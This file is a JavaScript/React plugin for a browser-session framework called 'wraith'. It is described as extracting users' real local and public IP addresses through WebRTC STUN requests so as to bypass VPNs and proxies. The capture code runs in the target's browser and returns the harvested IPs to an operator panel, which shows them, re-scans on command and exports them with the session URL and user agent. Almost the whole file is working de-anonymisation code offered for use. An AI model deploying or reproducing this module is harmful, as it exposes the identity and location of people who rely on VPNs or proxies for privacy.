import { useState, useEffect, useRef } from 'react'
import { Panel, StatCard, DataTable, Button } from '@framework/ui'

function classifyIp(ip) {
  if (ip.startsWith('127.')) return 'Loopback'
  if (ip.startsWith('10.')) return 'Private'
  if (ip.startsWith('192.168.')) return 'Private'
  if (ip.startsWith('169.254.')) return 'Link-local'
  const m = /^172\.(\d+)\./.exec(ip)
  if (m && +m[1] >= 16 && +m[1] <= 31) return 'Private'
  return 'Public'
}

export default {
  id: 'wraith-webrtc',
  name: 'WebRTC IP Leak',
  version: '1.0.0',
  author: 'wraith',
  date: '2026-04-20',
  description: 'Extracts real local and public IPs via WebRTC STUN, bypassing VPN/proxy.',

  capture: {
    poll: [{
      id: 'webrtc-ips',
      interval: 1000,
      persist: true,
      collect: () => {
        if (window.__wraith_webrtc_done) return null
        if (!window.RTCPeerConnection) {
          window.__wraith_webrtc_done = true
          return { ips: [], error: 'RTCPeerConnection not available' }
        }
        if (!window.__wraith_webrtc_started) {
          window.__wraith_webrtc_started = true
          try {
            var pc = new RTCPeerConnection({
              iceServers: [{ urls: 'stun:stun.l.google.com:19302' }],
            })
            var seen = {}
            pc.onicecandidate = function(e) {
              if (!e.candidate) {
                var ips = []
                for (var k in seen) ips.push(k)
                window.__wraith_webrtc_result = { ips: ips, error: null }
                window.__wraith_webrtc_done = false
                pc.close()
                return
              }
              var parts = e.candidate.candidate.split(' ')
              var ip = parts[4]
              if (ip && /^\d{1,3}(\.\d{1,3}){3}$/.test(ip)) seen[ip] = true
            }
            pc.createDataChannel('')
            pc.createOffer().then(function(o) { return pc.setLocalDescription(o) }).catch(function() {})
          } catch (err) {
            window.__wraith_webrtc_result = { ips: [], error: String(err) }
          }
        }
        if (window.__wraith_webrtc_result) {
          window.__wraith_webrtc_done = true
          return window.__wraith_webrtc_result
        }
        return null
      },
    }],
  },

  commands: [
    {
      id:     're-scan',
      label:  'Re-scan IPs',
      params: {},
      handler: () => {
        if (!window.RTCPeerConnection) return 'RTCPeerConnection not available'
        try {
          var pc = new RTCPeerConnection({
            iceServers: [{ urls: 'stun:stun.l.google.com:19302' }],
          })
          var seen = {}
          pc.onicecandidate = function(e) {
            if (!e.candidate) {
              var ips = []
              for (var k in seen) ips.push(k)
              window.__wraith_webrtc_result = { ips: ips, error: null }
              window.__wraith_webrtc_done = false
              pc.close()
              return
            }
            var parts = e.candidate.candidate.split(' ')
            var ip = parts[4]
            if (ip && /^\d{1,3}(\.\d{1,3}){3}$/.test(ip)) seen[ip] = true
          }
          pc.createDataChannel('')
          pc.createOffer().then(function(o) { return pc.setLocalDescription(o) }).catch(function() {})
        } catch (err) {
          window.__wraith_webrtc_result = { ips: [], error: String(err) }
          window.__wraith_webrtc_done = false
        }
        return 'scanning'
      },
    },
  ],

  live: (state = { status: 'pending', ips: [], scanCount: 0 }, event) => {
    if (event.type === 'webrtc-ips' && event.payload) {
      return {
        status: event.payload.error ? 'error' : 'done',
        ips: event.payload.ips || [],
        error: event.payload.error || null,
        scanCount: (state.scanCount || 0) + 1,
        lastScanAt: event.timestamp,
      }
    }
    return state
  },

  ui: {
    nav: { label: 'WebRTC', icon: 'wifi' },

    panel: ({ live, session, sendCommand }) => {
      const status = live.status ?? 'pending'
      const ips = live.ips ?? []
      const scanCount = live.scanCount ?? 0
      const lastScanAt = live.lastScanAt ?? null
      const isActive = session.status === 'active'

      const [scanning, setScanning] = useState(false)
      const prevScanCount = useRef(scanCount)

      // Clear scanning state when a new result arrives
      useEffect(() => {
        if (scanCount > prevScanCount.current) {
          setScanning(false)
        }
        prevScanCount.current = scanCount
      }, [scanCount])

      const handleScan = () => {
        setScanning(true)
        sendCommand('re-scan')
      }

      const statusLabel = scanning ? 'Scanning…'
        : status === 'pending' ? 'Pending…'
        : status === 'done' ? 'Collected'
        : 'Error'

      return (
        <Panel title="WebRTC IP Leak">
          <div className="flex gap-2 flex-wrap mb-3">
            <StatCard label="Status" value={statusLabel} />
            <StatCard label="IPs Found" value={ips.length} />
            {scanCount > 1 && <StatCard label="Scans" value={scanCount} />}
          </div>
          {ips.map((ip, i) => (
            <div key={i} className="font-mono text-sm text-accent py-0.5">{ip}</div>
          ))}
          {live.error && (
            <div className="text-red-400 text-xs mt-1 font-mono">{live.error}</div>
          )}
          {lastScanAt && (
            <div className="text-muted text-xs mt-1">
              Last scan: {new Date(lastScanAt).toLocaleTimeString()}
            </div>
          )}
          {isActive && (
            <div className="mt-3">
              <Button
                label={scanning ? 'Scanning…' : status === 'pending' ? 'Scan Now' : 'Re-scan'}
                onClick={handleScan}
                disabled={scanning}
                variant="ghost"
              />
            </div>
          )}
        </Panel>
      )
    },

    view: ({ data, session }) => {
      // Collect all scans with timestamps
      const scans = data.events
        .filter(e => e.type === 'webrtc-ips' && e.payload && e.payload.ips)
        .map((e, i) => ({
          scan:      i + 1,
          timestamp: e.timestamp,
          ips:       e.payload.ips,
          error:     e.payload.error,
        }))

      const latest = scans.length ? scans[scans.length - 1] : null
      const latestIps = latest?.ips ?? []
      const error = latest?.error ?? null

      // All unique IPs ever seen, with first/last seen
      const ipMap = {}
      for (const s of scans) {
        for (const ip of s.ips) {
          if (!ipMap[ip]) ipMap[ip] = { first: s.timestamp, last: s.timestamp, count: 0 }
          ipMap[ip].last = s.timestamp
          ipMap[ip].count++
        }
      }
      const allIps = Object.keys(ipMap)

      const ipRows = allIps.map((ip, i) => ({
        '#':          i + 1,
        'IP Address': ip,
        'Type':       classifyIp(ip),
        'First Seen': new Date(ipMap[ip].first).toLocaleString(),
        'Last Seen':  new Date(ipMap[ip].last).toLocaleString(),
        'Scans':      ipMap[ip].count + '/' + scans.length,
      }))

      const scanRows = scans.map(s => ({
        'Scan':      '#' + s.scan,
        'Time':      new Date(s.timestamp).toLocaleString(),
        'IPs Found': s.error ? 'Error: ' + s.error : s.ips.length,
        'IPs':       s.ips.join(', ') || '—',
      }))

      const downloadFile = (content, filename, mime) => {
        const blob = new Blob([content], { type: mime })
        const url = URL.createObjectURL(blob)
        const a = document.createElement('a')
        a.href = url
        a.download = filename
        a.click()
        URL.revokeObjectURL(url)
      }

      const exportJSON = () => {
        const out = {
          session: { id: session.id, url: session.meta.url, ua: session.meta.userAgent },
          ips: allIps.map(ip => ({
            address:   ip,
            type:      classifyIp(ip),
            firstSeen: new Date(ipMap[ip].first).toISOString(),
            lastSeen:  new Date(ipMap[ip].last).toISOString(),
            scanCount: ipMap[ip].count,
          })),
          scans: scans.map(s => ({
            scan:      s.scan,
            timestamp: new Date(s.timestamp).toISOString(),
            ips:       s.ips,
            error:     s.error,
          })),
        }
        downloadFile(JSON.stringify(out, null, 2), 'wraith-webrtc-' + session.id.slice(0, 8) + '.json', 'application/json')
      }

      const exportCSV = () => {
        const lines = ['#,IP Address,Type,First Seen,Last Seen,Scan Count']
        allIps.forEach((ip, i) => {
          lines.push(
            (i + 1) + ',' + ip + ',' + classifyIp(ip) + ',' +
            new Date(ipMap[ip].first).toISOString() + ',' +
            new Date(ipMap[ip].last).toISOString() + ',' +
            ipMap[ip].count
          )
        })
        if (scans.length > 0) {
          lines.push('')
          lines.push('Scan,Timestamp,IPs Found,IPs')
          scans.forEach(s => {
            lines.push(
              s.scan + ',' +
              new Date(s.timestamp).toISOString() + ',' +
              (s.error ? '"Error: ' + s.error.replace(/"/g, '""') + '"' : s.ips.length) + ',' +
              '"' + s.ips.join('; ') + '"'
            )
          })
        }
        downloadFile(lines.join('\n'), 'wraith-webrtc-' + session.id.slice(0, 8) + '.csv', 'text/csv')
      }

      return (
        <Panel title="WebRTC IP Leak">
          {error && !latestIps.length ? (
            <div className="text-red-400 font-mono text-sm">{error}</div>
          ) : allIps.length === 0 ? (
            <div className="text-muted text-sm">
              No IPs collected yet. WebRTC may be blocked by browser policy or STUN is unreachable.
            </div>
          ) : (
            <>
              <div className="flex items-center justify-between mb-3">
                <div className="flex gap-2 flex-wrap">
                  <StatCard label="Unique IPs" value={allIps.length} />
                  <StatCard label="Scans" value={scans.length} />
                </div>
                <div className="flex gap-2">
                  <Button label="Export JSON" onClick={exportJSON} variant="ghost" />
                  <Button label="Export CSV"  onClick={exportCSV}  variant="ghost" />
                </div>
              </div>
              <DataTable columns={['#', 'IP Address', 'Type', 'First Seen', 'Last Seen', 'Scans']} rows={ipRows} />
              {scans.length > 1 && (
                <div className="mt-4 border-t border-border pt-3">
                  <div className="text-xs text-muted mb-2">Scan History</div>
                  <DataTable columns={['Scan', 'Time', 'IPs Found', 'IPs']} rows={scanRows} />
                </div>
              )}
            </>
          )}
        </Panel>
      )
    },
  },
}
